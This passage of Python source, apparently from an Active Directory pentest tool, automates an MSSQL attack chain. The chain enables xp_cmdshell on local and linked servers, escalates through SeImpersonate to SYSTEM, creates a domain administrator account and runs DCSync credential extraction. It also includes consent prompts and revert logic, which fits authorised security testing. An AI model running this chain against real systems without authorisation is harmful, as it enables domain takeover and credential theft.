                            cleanup_behavior="remove_directory_and_runtime",
                        )
                    else:
                        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
                            add_runtime_admin_to_edge,
                        )

                        add_runtime_admin_to_edge(
                            shell,
                            target_domain,
                            username=admin_user,
                            host_identifier=target_host,
                            target_hostname=target_fqdn or None,
                            source="mssql_seimpersonate_escalation",
                            evidence={
                                "action": "add_to_local_administrators",
                                "technique": "mssql_" + result.technique,
                            },
                        )
                except Exception as membership_exc:  # noqa: BLE001
                    telemetry.capture_exception(membership_exc)
                    print_exception(exception=membership_exc)
                    print_info_debug(
                        "MSSQL SYSTEM escalation follow-up: group membership "
                        "changed on the target, but ADscan could not update the "
                        "runtime membership snapshot."
                    )

            if result.membership_confirmed:
                try:
                    target_pdc_ip, skip_live_verification = (
                        _resolve_target_pdc_for_extraction(
                            shell,
                            domain=domain,
                            target_domain=target_domain,
                            kdc_host=kdc_host,
                            source_host=source_host,
                            username=username,
                            password=password,
                            linked_server=linked_server,
                            xp_result=xp_result,
                        )
                    )
                    if skip_live_verification:
                        print_info_debug(
                            "MSSQL SYSTEM escalation follow-up: "
                            f"{mark_sensitive(target_domain, 'domain')} is "
                            "unreachable from the current vantage; trusting the "
                            "credential without live re-verification (SYSTEM and "
                            "admin-group membership were already proven over the "
                            "linked-server SQL channel)."
                        )

                    _store_escalated_admin_credential(
                        shell,
                        domain=target_domain,
                        username=admin_user,
                        password=admin_pw,
                        is_dc=is_dc,
                        created=create_new_account,
                        host=target_host,
                        host_fqdn=target_fqdn,
                        pdc_ip=target_pdc_ip or None,
                        trusted_manual_validation=skip_live_verification,
                    )

                    # 7b) SYSTEM-on-DC: the box we just proved SYSTEM on IS a
                    # domain controller of target_domain, so this session
                    # already has everything a Domain Admin has on it —
                    # attempt DCSync directly with the credential we just
                    # minted (now genuinely in the domain's Administrators, per the is_dc fix
                    # above) instead of relying only on add_credential's
                    # generic DA-detection prompt chain, which has no
                    # registry-hive fallback when dynamic RPC (DRSUAPI) is
                    # firewalled over a pivot. Skipped when the DC is known
                    # unreachable from this vantage (skip_live_verification) —
                    # a fresh connection attempt there cannot succeed either.
                    if is_dc and target_pdc_ip and not skip_live_verification:
                        _attempt_dc_credential_extraction(
                            shell,
                            target_domain=target_domain,
                            target_pdc_ip=target_pdc_ip,
                            target_fqdn=target_fqdn,
                            target_label=target_label,
                            admin_user=admin_user,
                            admin_pw=admin_pw,
                        )
                except Exception as cred_exc:  # noqa: BLE001
                    telemetry.capture_exception(cred_exc)
                    print_exception(exception=cred_exc)
            else:
                # RC1 (HTB DarkZero cross-forest): distinguish an INCONCLUSIVE
                # verify from a real add FAILURE. When the ``net group /add``
                # itself succeeded (``result.add_succeeded``) but the post-hoc
                # RID-512 LDAP verify came back inconclusive over the pivot (both
                # queries timed out / the bind failed without raising — see the
                # [ldap-group-rid] ... INCONCLUSIVE diagnostic), the account
                # genuinely IS a Domain Admin (the machine-account DCSync below
                # succeeds as proof). Hand the credential off exactly like the
                # ``skip_live_verification`` trust path (7 above): the SYSTEM
                # session + a successful privileged group /add over the
                # linked-server SQL channel already proved the escalation, so a
                # frail LDAP verify over the pivot must not drop it. This is what
                # lets ``handle_privs`` run its standard ask_for_user_privs (gated
                # on ``updated_auth_status != "pwned"``) FROM the minted DA, which
                # is what discovers and executes the outbound cross-domain path
                # (DA -> DCSync -> CrossOrgTgtDelegation -> darkzero.htb). We do
                # NOT force ask_for_user_privs — handle_privs owns that decision
                # and is a no-op when the domain is already pwned or when we are
                # mid attack-path execution.
                #
                # Only an ``add_succeeded=False`` (a genuine add FAILURE) skips
                # the handoff — trusting THAT would hand a non-privileged
                # credential downstream. The runtime membership snapshot
                # (memberships.json) is NOT written here (that stays gated on the
                # confirmed path above), per "only write a membership you have
                # PROVEN": add_credential re-verifies the credential in its own
                # flow, but the durable snapshot must reflect only confirmed adds.
                if result.add_succeeded:
                    try:
                        target_pdc_ip, skip_live_verification = (
                            _resolve_target_pdc_for_extraction(
                                shell,
                                domain=domain,
                                target_domain=target_domain,
                                kdc_host=kdc_host,
                                source_host=source_host,
                                username=username,
                                password=password,
                                linked_server=linked_server,
                                xp_result=xp_result,
                            )
                        )
                        print_info_debug(
                            "MSSQL SYSTEM escalation follow-up: group /add "
                            "succeeded but RID-512 verify was INCONCLUSIVE over "
                            "the pivot; trusting the credential and handing it off "
                            "(handle_privs decides whether to search attack paths "
                            "from it)."
                        )
                        _store_escalated_admin_credential(
                            shell,
                            domain=target_domain,
                            username=admin_user,
                            password=admin_pw,
                            is_dc=is_dc,
                            created=create_new_account,
                            host=target_host,
                            host_fqdn=target_fqdn,
                            pdc_ip=target_pdc_ip or None,
                            trusted_manual_validation=True,
                        )
                    except Exception as inconclusive_handoff_exc:  # noqa: BLE001
                        telemetry.capture_exception(inconclusive_handoff_exc)
                        print_exception(exception=inconclusive_handoff_exc)
                else:
                    print_info_debug(
                        "MSSQL SYSTEM escalation follow-up: group /add FAILED "
                        "(add_succeeded=False); skipping credential handoff."
                    )
                # RC: even though the FRESHLY-MINTED account's group membership
                # could not be confirmed (e.g. a single immediate RID-512 LDAP
                # probe returned inconclusive over the pivot, or replication
                # lag), a proven SYSTEM session on a DC of target_domain does
                # NOT depend on that account for domain-credential extraction:
                # SYSTEM on a writable DC IS that DC's own machine account
                # (<HOSTNAME>$), which carries DS-Replication-Get-Changes-All
                # by default. Attempt the SAME machine-account/DCSync
                # extraction here too, decoupled from membership_confirmed —
                # this is what let HTB DarkZero's cross-forest DC02 SYSTEM
                # proof still yield the domain credential dump even though the
                # created-account verify came back inconclusive. The minted
                # admin_user/admin_pw are still passed as the FIRST DCSync
                # attempt's credential (cheap path when they genuinely landed
                # in Domain Admins); the underlying extraction is conservative
                # about escalating to the machine-account fallback (see
                # _attempt_dc_credential_extraction's docstring), so this never
                # trusts or hands off the unconfirmed credential downstream --
                # only a machine-account hash or DCSync'd domain secrets are
                # ever persisted.
                if is_dc:
                    try:
                        target_pdc_ip, skip_live_verification = (
                            _resolve_target_pdc_for_extraction(
                                shell,
                                domain=domain,
                                target_domain=target_domain,
                                kdc_host=kdc_host,
                                source_host=source_host,
                                username=username,
                                password=password,
                                linked_server=linked_server,
                                xp_result=xp_result,
                            )
                        )
                        if target_pdc_ip and not skip_live_verification:
                            _attempt_dc_credential_extraction(
                                shell,
                                target_domain=target_domain,
                                target_pdc_ip=target_pdc_ip,
                                target_fqdn=target_fqdn,
                                target_label=target_label,
                                admin_user=admin_user,
                                admin_pw=admin_pw,
                            )
                    except Exception as extract_unconfirmed_exc:  # noqa: BLE001
                        telemetry.capture_exception(extract_unconfirmed_exc)
                        print_exception(exception=extract_unconfirmed_exc)

            # 8) DEFER removing the minted account — do NOT revert it here.
            # add_credential (step 7) only ran the SYNCHRONOUS privilege
            # sweeps; attack-path materialization and later scan phases are a
            # SEPARATE, LATER pass that re-authenticates using whatever
            # credential domains_data currently holds for target_domain — if
            # this account were deleted now, that later pass authenticates as
            # a principal the KDC has never heard of
            # (KDC_ERR_C_PRINCIPAL_UNKNOWN). Register it for a scan-end
            # reconciliation instead (mirrors the deferred xp_cmdshell
            # revert): the account stays alive through every later consumer,
            # and do_exit reverts it via a plain LDAP delete once the account
            # genuinely has nothing left to authenticate for. See
            # services/mssql_admin_account_cleanup.py.
            #
            # ONLY a CREATE_NEW account is ever a cleanup candidate — a
            # REUSE_EXISTING account is one the operator already owned before
            # this follow-up ran; it pre-existed and must never be queued for
            # deletion (session.minted_account_change_id is also None in that
            # case, since _finalize_with_admin_add only registers a ledger
            # record when create_user=True, but the create_new_account gate
            # here makes the invariant explicit rather than incidental).
            if create_new_account:
                try:
                    from adscan_internal.services.mssql_admin_account_cleanup import (  # noqa: PLC0415
                        owe_removal_at_route_end,
                        register_deferred_admin_account_revert,
                    )

                    _store_host = _created_local_admin_store_host(
                        target_host, target_fqdn
                    )
                    register_deferred_admin_account_revert(
                        shell,
                        change_id=session.minted_account_change_id,
                        domain=target_domain,
                        username=admin_user,
                        is_dc=is_dc,
                        target_host=target_host,
                        target_hostname=target_fqdn,
                        store_host=_store_host,
                    )
                    # A member server's account is LOCAL to that host: only this
                    # route's next steps can sign in as it, so it is removed when
                    # the route ends (CLAUDE.md, route-consumed artifacts) and is
                    # the route's own created material. A domain controller's
                    # account is a domain principal that later phases still
                    # authenticate as; its removal stays with the end of the run.
                    if not is_dc:
                        owe_removal_at_route_end(
                            shell,
                            domain=target_domain,
                            username=admin_user,
                            host=_store_host,
                            change_id=session.minted_account_change_id,
                        )
                except Exception as revert_exc:  # noqa: BLE001
                    telemetry.capture_exception(revert_exc)
                    print_exception(exception=revert_exc)
            else:
                print_info_debug(
                    "MSSQL SYSTEM escalation follow-up: reused an already-owned "
                    f"account ({mark_sensitive(admin_user, 'user')}); no cleanup "
                    "revert queued (it pre-existed this follow-up)."
                )
        finally:
            try:
                session.teardown()
            except Exception as teardown_exc:  # noqa: BLE001
                telemetry.capture_exception(teardown_exc)
                print_exception(exception=teardown_exc)
    except Exception as exc:  # noqa: BLE001 - follow-up must never crash the step
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(f"MSSQL SYSTEM escalation follow-up raised: {exc}.")
        if step.tried:
            # Tried and interrupted by an error: the shared resolver classifies
            # the cause from the text (``cause_not_recorded`` when nothing does).
            step.record("attempted", {"fail_reason": f"execution_error: {exc}"})
    finally:
        # 9) ALWAYS revert the deferred xp_cmdshell exactly once.
        revert_deferred_xp_cmdshell(
            shell,
            domain=domain,
            host=source_host,
            username=username,
            password=password,
            xp_result=xp_result,
        )


def run_mssql_postauth_workflow(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    workflow_intent: str = "default",
    escalation_chain: set[tuple[str, str]] | None = None,
) -> dict[str, object]:
    """Run the MSSQL post-auth workflow under its memory boundary.

    The workflow (:func:`_run_mssql_postauth_workflow`) reads replies of a size
    the server decides. It runs as the ``mssql_post_auth`` stage: past the stage
    line it stops with a declared coverage gap instead of growing until the
    process is killed.
    """
    try:
        state_dir: str | None = os.path.join(
            _get_workspace_dir(shell), shell.domains_dir, domain, "mssql"
        )
    except Exception:  # noqa: BLE001 - no workspace: the stop is still declared
        state_dir = None
    stopped, result = run_post_auth_bounded(
        shell,
        domain,
        host,
        lambda: _run_mssql_postauth_workflow(
            shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            workflow_intent=workflow_intent,
            escalation_chain=escalation_chain,
        ),
        state_dir=state_dir,
    )
    if stopped:
        return {
            "completed": False,
            "stopped_for_memory": True,
            "error": "The MSSQL review stopped within the available memory.",
        }
    return result


def _run_mssql_postauth_workflow(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    workflow_intent: str = "default",
    escalation_chain: set[tuple[str, str]] | None = None,
) -> dict[str, object]:
    """Run the premium MSSQL post-auth workflow for low-priv and linked-server paths.

    This is the native-stack implementation: a single privilege sweep
    against impacket TDS replaces the old four-call NetExec subprocess
    chain (verify_authentication → enable_xp_cmdshell → enum_linked_servers
    → enable_linked_xp_cmdshell). The premium sweep card is emitted up
    front so the operator sees the full fingerprint before any
    follow-ups run.
    """
    marked_host = mark_sensitive(host, "hostname")
    marked_user = mark_sensitive(username, "user")
    print_operation_header(
        "MSSQL Post-Auth Workflow",
        details={
            "Domain": domain,
            "Host": host,
            "Username": username,
        },
        icon="🗄️",
    )

    from adscan_internal.models.domain import resolve_dc_ip

    _kdc_host = resolve_dc_ip(
        (getattr(shell, "domains_data", None) or {}).get(domain) or {}
    )
    # Kerberos-first, posture-aware NTLM fallback (SSOT). When ``password`` is a
    # ``.ccache`` and the SQL instance has no ``MSSQLSvc`` SPN, Kerberos fails
    # (``KDC_ERR_S_PRINCIPAL_UNKNOWN``); the sticky fallback lets the whole
    # workflow self-heal over NTLM. Returns ``None`` (no-op) for a plain
    # password / NT hash or when NTLM is known-blocked by posture.
    from adscan_internal.services.mssql_auth import (
        resolve_mssql_ntlm_fallback_secret,
    )

    _ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
        shell,
        domain=domain,
        username=username,
        wire_secret=password,
        password=password,
    )
    # Multi-homed split: connect to the reachable IP (impacket TDS resolves the
    # name itself and takes only getaddrinfo()[0], dead-ending on an unreachable
    # NIC), keep the FQDN as the Kerberos SPN. See CLAUDE.md "Resolving a host to
    # its reachable IP".
    from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
        resolve_connect_and_spn,
    )

    connect_host, spn_host = resolve_connect_and_spn(
        shell, host=host, domain=domain, resolver_ip=_kdc_host, service="mssql", probe_port=1433
    )
    backend = ImpacketMSSQLBackend(
        host=connect_host,
        domain=domain,
        kerberos_target_hostname=spn_host,
        kdc_host=_kdc_host,
        ntlm_fallback_secret=_ntlm_fallback_secret,
    )
    sweep = backend.sweep_privileges(
        domain=domain,
        username=username,
        secret=password,
        timeout=90,
    )
    if sweep is None:
        print_error(
            f"Could not authenticate to MSSQL as {marked_user} on {marked_host}."
        )
        return {
            "completed": False,
            "error": "auth_not_confirmed",
        }

    print_success(f"[bold]Login confirmed[/bold]  {marked_user} @ {marked_host}")
    print_mssql_sweep_card(sweep)

    execution_path: MssqlExecutionPath | None = None

    # Not sysadmin → escalation to a Domain Admin is the highest-value path; try
    # it FIRST, regardless of whether xp_cmdshell happens to be enabled. A
    # non-sysadmin cannot EXECUTE xp_cmdshell anyway, so the ENABLED branch below
    # is a dead end for non-sysadmins. ``_try_mssql_s4u2self_as_da`` returns None
    # (current flow unchanged, byte-identical to before) when its preconditions
    # fail, the operator declines, or the impersonated DA is not sysadmin —
    # so non-applicable cases fall straight through to the existing tree.
    if not sweep.is_sysadmin:
        s4u_path = _try_mssql_s4u2self_as_da(
            shell,
            domain=domain,
            host=host,
            service_account_username=username,
            service_account_secret=password,
            backend=backend,
            kdc_host=_kdc_host,
            escalation_chain=escalation_chain,
        )
        if s4u_path is not None:
            # The recursive re-entry as the Domain Admin already ran the full
            # xp_cmdshell → exec chain; do not run the low-priv follow-ups again.
            return {
                "completed": True,
                "execution_available": True,
                "execution_mode": s4u_path.mode,
                "linked_server": s4u_path.linked_server,
                "escalation": "s4u2self_da",
            }

    # The option reading as ENABLED does NOT imply the current principal can use
    # it, and DISABLED does NOT imply we cannot enable it. The reliable signals
    # are ground truth, not role inference:
    #   1. Enabling xp_cmdshell requires the ALTER SETTINGS server permission,
    #      held by sysadmin AND by serveradmin AND by any login explicitly
    #      granted it. So we ATTEMPT the enable regardless of role when the
    #      option is off — it is harmless (just fails) when we lack permission,
    #      and unlocks the path for serveradmin / ALTER-SETTINGS logins that the
    #      old is_sysadmin-only gate dead-ended.
    #   2. Real usability is then confirmed by actually invoking a benign
    #      command (sysadmin is always usable when enabled; otherwise probe),
    #      because an enabled option still fails for a non-sysadmin without an
    #      EXECUTE grant AND a configured proxy account.
    # If we enabled it ourselves but it turns out NOT usable, we revert our
    # config change (hygiene — do not leave xp_cmdshell on if it bought us
    # nothing) and fall through to the remaining diagnostic checks.
    xp_enabled = sweep.xp_cmdshell == XpCmdshellStatus.ENABLED
    enabled_by_us = False
    original_advanced_on = False
    # ID of the ledger record for the LOCAL enable (None until we register it).
    local_change_id: str | None = None
    # (linked_server_name, ledger_change_id | None) for every linked server we
    # enabled xp_cmdshell on — tracked so EACH is reverted at exit, not just the
    # one that yielded a usable path.
    linked_enabled: list[tuple[str, str | None]] = []

    if not xp_enabled:
        # The option is off, so enabling it is an ACTUAL configuration change:
        # consent + ledger-register + enable are done ONCE in the shared SSOT
        # helper (also used by the attack-step primitive). The revert closure
        # below reads the outcome fields to restore exactly what WE changed.
        _local_enable = _ensure_xp_cmdshell_enabled_local(
            shell,
            backend,
            domain=domain,
            host=host,
            username=username,
            secret=password,
            marked_host=marked_host,
            marked_user=marked_user,
            currently_enabled=False,
        )
        xp_enabled = _local_enable.xp_enabled
        enabled_by_us = _local_enable.enabled_by_us
        original_advanced_on = _local_enable.original_advanced_on
        local_change_id = _local_enable.local_change_id

    def _revert_local_xp_cmdshell() -> None:
        """Restore the LOCAL xp_cmdshell to its pre-engagement state if WE enabled it.

        Delegates to :func:`_revert_xp_cmdshell_enable` (the shared revert
        precedence with a confirming re-read). Idempotent: a no-op once reverted
        (``enabled_by_us`` cleared).
        """
        nonlocal enabled_by_us, local_change_id
        if not enabled_by_us:
            return
        print_info_debug(
            f"Reverting xp_cmdshell on {marked_host} to its pre-engagement state "
            "(ADscan enabled it; restoring the original configuration)."
        )
        _revert_xp_cmdshell_enable(
            shell,
            backend,
            domain=domain,
            username=username,
            password=password,
            host=host,
            linked_server=None,
            change_id=local_change_id,
            original_advanced_on=original_advanced_on,
        )
        enabled_by_us = False
        local_change_id = None

    def _revert_linked_xp_cmdshell() -> None:
        """Disable xp_cmdshell on every linked server WE enabled it on.

        Each link goes through :func:`_revert_xp_cmdshell_enable` (the shared
        revert precedence, re-read over the link). Idempotent: drains the
        tracked list.
        """
        if not linked_enabled:
            return
        pending = list(linked_enabled)
        linked_enabled.clear()
        for linked_name, change_id in pending:
            print_info_debug(
                f"Reverting linked-server xp_cmdshell on "
                f"{mark_sensitive(linked_name, 'hostname')} (enabled via {marked_host})."
            )
            _revert_xp_cmdshell_enable(
                shell,
                backend,
                domain=domain,
                username=username,
                password=password,
                host=host,
                linked_server=linked_name,
                change_id=change_id,
                original_advanced_on=False,
            )

    def _revert_xp_cmdshell_if_we_enabled() -> None:
        """Single revert entry point for EVERY xp_cmdshell change we made.

        Reverts the local enable AND all linked-server enables through the one
        ledger-backed path, so there is no competing best-effort revert. Safe to
        call from multiple exit points — each half is idempotent.
        """
        _revert_local_xp_cmdshell()
        _revert_linked_xp_cmdshell()

    # Ground-truth usability: sysadmin is always usable when enabled; otherwise
    # probe by running a benign command (single probe).
    xp_usable = xp_enabled and (
        sweep.is_sysadmin
        or _verify_xp_cmdshell_executable(
            backend,
            domain=domain,
            username=username,
            secret=password,
        )
    )
    print_info_debug(
        f"xp_cmdshell usability for {marked_user} on {marked_host}: "
        f"enabled={xp_enabled}, usable={xp_usable}, enabled_by_us={enabled_by_us}."
    )

    if xp_enabled and xp_usable:
        execution_path = MssqlExecutionPath(
            mode="xp_cmdshell",
            identity=sweep.identity.system_user or None,
        )
    else:
        # We changed server config but the path is not usable (e.g. enabled
        # via serveradmin but the proxy account is missing, so execution still
        # denies). Revert our change so we do not leave xp_cmdshell on for
        # nothing, then fall through to the remaining checks.
        _revert_xp_cmdshell_if_we_enabled()
        print_info(
            "No usable local xp_cmdshell path; checking linked-server / "
            "impersonation paths."
        )

    if execution_path is None and sweep.linked_servers:
        linked_names = [ls.name for ls in sweep.linked_servers]
        persisted_path = _persist_mssql_linked_servers(
            shell,
            domain=domain,
            host=host,
            username=username,
            linked_servers=linked_names,
        )
        print_info(
            f"Persisted linked-server inventory to {mark_sensitive(persisted_path, 'path')}."
        )
        _ls_tree_lines: list[str] = []
        for _ls_idx, _ls_name in enumerate(linked_names):
            _ls_connector = "├─" if _ls_idx < len(linked_names) - 1 else "└─"
            _ls_tree_lines.append(
                f"  {_ls_connector} {mark_sensitive(_ls_name, 'hostname')}"
            )
        _ls_tree_body = "\n".join(_ls_tree_lines)
        print_info(
            f"[bold]{marked_host}[/bold] has {len(linked_names)} linked server(s):\n"
            f"{_ls_tree_body}"
        )
        for linked in sweep.linked_servers:
            marked_link = mark_sensitive(linked.name, "hostname")
            # Enabling xp_cmdshell on a linked server is ALSO a configuration
            # change on a client system — consent + ledger-register + enable are
            # done ONCE in the shared SSOT helper (also used by the attack-step
            # primitive), so each enabled link is reverted at scan end.
            _link_enable = _ensure_xp_cmdshell_enabled_linked(
                shell,
                backend,
                domain=domain,
                host=host,
                linked_server=linked.name,
                username=username,
                secret=password,
            )
            if _link_enable.declined or not _link_enable.enabled:
                continue
            # Track the successful enable so EVERY enabled link is reverted at
            # exit, not just the one that yields a usable path.
            linked_enabled.append((linked.name, _link_enable.change_id))
            print_success(
                f"xp_cmdshell enabled successfully on linked server {marked_link}."
            )
            whoami_exec = backend.execute_command(
                domain=domain,
                username=username,
                secret=password,
                command="whoami",
                host=host,
                linked_server=linked.name,
                timeout=120,
            )
            if not whoami_exec.success or not whoami_exec.stdout_lines:
                print_warning(
                    "Linked-server command validation did not succeed on "
                    f"{marked_link}. Trying the next linked server."
                )
                continue
            identity = whoami_exec.stdout_lines[0].strip()
            print_success(
                f"[bold]Execution path confirmed[/bold]: "
                f"{marked_host} -> {marked_link} "
                f"as [bold]{mark_sensitive(identity, 'user') if identity else 'unknown'}[/bold]."
            )
            execution_path = MssqlExecutionPath(
                mode="linked_xpcmd",
                linked_server=linked.name,
                identity=identity or None,
            )
            break

    if execution_path is None:
        # No local AND no linked xp_cmdshell path: there is NO command-execution
        # surface at all. run_mssql_check_impersonate() drives `whoami /priv`
        # THROUGH xp_cmdshell — calling it here would be a guaranteed-fail
        # round-trip ("EXECUTE permission denied"), not a real privilege check.
        # Skip it honestly and fall through to the low-privilege filesystem
        # review, which needs no command execution at all (xp_dirtree).
        print_info(
            f"No command-execution surface on {marked_host}; privilege check not "
            "applicable from the DB layer. Falling back to a low-privilege "
            "filesystem review."
        )
        _revert_xp_cmdshell_if_we_enabled()
        review_result = _run_mssql_low_privilege_file_review(
            shell,
            backend,
            domain=domain,
            host=host,
            username=username,
            password=password,
        )
        return {
            "completed": True,
            "execution_available": False,
            "low_privilege_file_review": review_result,
        }

    if execution_path.identity:
        _mode_label = (
            "local xp_cmdshell"
            if execution_path.mode == "xp_cmdshell"
            else f"linked server ({mark_sensitive(execution_path.linked_server or '', 'hostname')})"
        )
        print_info(
            f"Running as [bold]{mark_sensitive(execution_path.identity, 'user')}[/bold] "
            f"via {_mode_label}."
        )

    if workflow_intent in {"default", "pivot_search", "pivot_relaunch"}:
        check_pivot_reachability_via_mssql(
            shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            execution_path=execution_path,
            offer_post_pivot_owned_followup=(workflow_intent != "pivot_relaunch"),
        )
    # Escalate first (SeImpersonate -> SYSTEM): the highest-value step. The
    # MSSQL-level filesystem / sensitive-data search is a FALLBACK — run it only
    # when the escalation did NOT obtain elevated access (SeImpersonate absent,
    # declined, or the takeover failed). When we reach SYSTEM/DA, the loot comes
    # from that surface, so the MSSQL filesystem search is skipped.
    escalated = run_mssql_check_impersonate(
        shell,
        domain=domain,
        host=host,
        username=username,
        password=password,
    )
    mapping_result = None
    if not escalated:
        print_info(
            "No SYSTEM escalation from this surface; running the MSSQL filesystem "
            "sensitive-data search as a fallback."
        )
        try:
            mapping_result = _run_mssql_filesystem_mapping(
                shell,
                domain=domain,
                host=host,
                username=username,
                password=password,
                execution_path=execution_path,
            )
        finally:
            # The file review is where the memory stage is asked whether to go
            # on. A stop there leaves through here, so xp_cmdshell is still put
            # back (the call below is then a no-op).
            _revert_xp_cmdshell_if_we_enabled()
    # Engagement done with the local xp_cmdshell path: restore the config if we
    # enabled it (success path included) — ADscan always leaves the system as
    # it was found.
    _revert_xp_cmdshell_if_we_enabled()
    return {
        "completed": True,
        "execution_available": True,
        "execution_mode": execution_path.mode,
        "linked_server": execution_path.linked_server,
        "filesystem_mapping": mapping_result,
    }


def run_mssql_check_impersonate(
    shell: MssqlShell, *, domain: str, host: str, username: str, password: str
) -> bool:
    """Check SeImpersonatePrivilege via MSSQL and trigger follow-up prompt."""
    marked_host = mark_sensitive(host, "hostname")
    marked_username = mark_sensitive(username, "user")
    print_operation_header(
        "MSSQL SeImpersonate Check",
        details={
            "Domain": domain,
            "Host": host,
            "Username": username,
            "Command": "whoami /priv",
        },
        icon="🧩",
    )
    print_info(f"Checking SeImpersonate privileges on host {marked_host}")

    service = ExploitationService()
    posture_snapshot = None
    posture_sink = None
    kdc_host = None
    try:
        from adscan_internal.models.domain import resolve_dc_ip
        from adscan_internal.services.domain_posture import get_posture
        from adscan_internal.services.posture_sink import (
            make_workspace_posture_sink,
        )

        domains_data = getattr(shell, "domains_data", None)
        if isinstance(domains_data, dict):
            posture_snapshot = get_posture(domains_data, domain=domain)
            posture_sink = make_workspace_posture_sink(domains_data)
            # DC/KDC IP so impacket's self-minted Kerberos requests reach the
            # KDC without relying on container AD DNS.
            kdc_host = resolve_dc_ip(domains_data.get(domain) or {})
    except Exception as posture_exc:
        telemetry.capture_exception(posture_exc)
        print_exception(exception=posture_exc)

    result = service.mssql.check_seimpersonate(
        host=host,
        username=username,
        password=password,
        domain=domain,
        timeout=60,
        posture_snapshot=posture_snapshot,
        posture_sink=posture_sink,
        domain_for_posture=domain,
        kdc_host=kdc_host,
    )

    try:
        properties = {"has_privilege": bool(result.has_privilege)}
        properties.update(build_lab_event_fields(shell=shell, include_slug=True))
        telemetry.capture("mssql_seimpersonate_checked", properties)
    except Exception as e:  # pragma: no cover
        telemetry.capture_exception(e)
        print_exception(exception=e)

    if result.has_privilege:
        _seimpers_body = RichText.assemble(
            (
                "SeImpersonatePrivilege confirmed for ",
                _COLOR_MUTED,
            ),
            (mark_sensitive(username, "user"), f"bold {_COLOR_CRIMSON}"),
            (" on ", _COLOR_MUTED),
            (mark_sensitive(host, "hostname"), f"bold {_COLOR_STEEL}"),
            ("\n\n", ""),
            (
                "This account can impersonate SYSTEM via a potato-class exploit.\n",
                _COLOR_MUTED,
            ),
            (
                "Next: run the takeover to escalate to SYSTEM-equivalent access.",
                _COLOR_MUTED,
            ),
        )
        print_panel(
            _seimpers_body,
            title=RichText.assemble(
                (" SeImpersonatePrivilege ", f"bold black on {_COLOR_CRIMSON}"),
                ("  local privilege escalation path confirmed", _COLOR_MUTED),
            ),
            border_style=_COLOR_CRIMSON,
            box=_BOX_ROUNDED,
            padding=(1, 2),
        )
        escalated = shell.ask_for_mssql_impersonate(domain, host, username, password)
        return bool(escalated)

    print_warning(
        f"SeImpersonatePrivilege not detected on {marked_host} for {marked_username}."
    )
    return False


def run_mssql_impersonate(
    shell: MssqlShell, *, domain: str, host: str, username: str, password: str
) -> bool:
    """SeImpersonate→SYSTEM via Stealth Payload v3 (adscan_potato).

    Delegates to :func:`run_mssql_takeover` — the legacy name is retained
    so existing call sites in the shell protocol continue to work without
    change.  New code should call :func:`run_mssql_takeover` directly.
    Returns whether the escalation succeeded.
    """
    return run_mssql_takeover(
        shell, domain=domain, host=host, username=username, password=password
    )


def _classify_minted_secret_kind(secret: str) -> str:
    """Classify a minted account secret (SSOT ``native_account_cleanup``).

    Returns one of ``"password"`` / ``"nt_hash"`` / ``"ccache"``.
    """
    from adscan_internal.services.native_account_cleanup import classify_secret_kind

    return classify_secret_kind(secret)


def _domain_dc(shell: MssqlShell, domain: str) -> tuple[str, str]:
    """``(dc_ip, dc_fqdn)`` for ``domain`` from the workspace (empty when unknown)."""
    from adscan_internal.services.native_account_cleanup import (  # noqa: PLC0415
        resolve_domain_dc,
    )

    return resolve_domain_dc(shell, domain)


def _delete_minted_account_as(
    shell: MssqlShell,
    candidate: Any,
    *,
    domain: str,
    host: str,
    admin_username: str,
    scope: str,
    kdc_ip: str | None = None,
) -> tuple[bool, str | None]:
    """Delete the minted account as ``candidate``, then re-read it.

    Thin delegate to the shared account-deletion transport
    (:func:`native_account_cleanup.delete_minted_account_as`). Never
    ``xp_cmdshell``: a freshly-minted Domain Admin is not a SQL sysadmin.
    """
    from adscan_internal.services.native_account_cleanup import (  # noqa: PLC0415
        delete_minted_account_as,
    )

    return delete_minted_account_as(
        getattr(shell, "domains_data", None) or {},
        candidate,
        domain=domain,
        host=host,
        username=admin_username,
        scope=scope,
        kdc_ip=kdc_ip,
    )


def _dc_escalation_group(shell: Any, domain: str) -> Any:
    """The group an MSSQL SYSTEM escalation uses on a domain controller.

    The domain's ``BUILTIN\\Administrators``, resolved by SID (``S-1-5-32-544``)
    to the name the directory gives it. It is the least privilege that carries
    the route on (replication), the same group a Group Policy immediate task
    places its account in. It was Domain Admins before 15.1.0.
    """
    from adscan_internal.services.builtin_principal_identity import (  # noqa: PLC0415
        BUILTIN_ADMINISTRATORS_SID,
        resolve_builtin_alias,
    )

    return resolve_builtin_alias(shell, domain, BUILTIN_ADMINISTRATORS_SID)


def _dc_administrators_label(shell: Any, domain: str) -> str:
    """The graph label of the domain's Administrators (``NAME@DOMAIN``), or ""."""
    name = str(getattr(_dc_escalation_group(shell, domain), "name", "") or "").strip()
    realm = str(domain or "").strip().upper()
    return f"{name.upper()}@{realm}" if name and realm else ""


def _escalation_group_name(shell: Any, domain: str, *, is_dc: bool) -> str:
    """The group the MSSQL escalation adds to, as recorded on the ledger entry.

    On a DC: the domain's Administrators (S-1-5-32-544) under the name the directory uses. On a
    member server: the host's local Administrators alias (RID 544), whose name
    follows that host's OS language, which the directory does not record; its
    revert goes through SAMR by RID, so the recorded label never drives an undo.
    """
    from adscan_internal.services.builtin_principal_identity import (  # noqa: PLC0415
        BUILTIN_ADMINISTRATORS_SID,
        ENGLISH_DEFAULT_ALIAS_NAMES,
    )

    if is_dc:
        return _dc_escalation_group(shell, domain).name
    return ENGLISH_DEFAULT_ALIAS_NAMES[BUILTIN_ADMINISTRATORS_SID]


def _remove_da_membership_as(
    shell: MssqlShell,
    candidate: Any,
    *,
    domain: str,
    pdc_host: str,
    admin_username: str,
) -> tuple[bool, str | None]:
    """Remove ``admin_username`` from the domain's Administrators as ``candidate``, then re-read.

    The group is addressed by its SID (``S-1-5-32-544``), which needs no
    name: a domain created in another language calls it something else, and a
    removal that names a group that does not exist would leave the change in
    place. Without a known domain SID the directory's own name is used.
    """
    from adscan_internal.services.native_account_cleanup import (  # noqa: PLC0415
        remove_group_member_as_candidate,
    )

    return remove_group_member_as_candidate(
        shell,
        candidate,
        domain=domain,
        group=_dc_escalation_group(shell, domain).directory_identity,
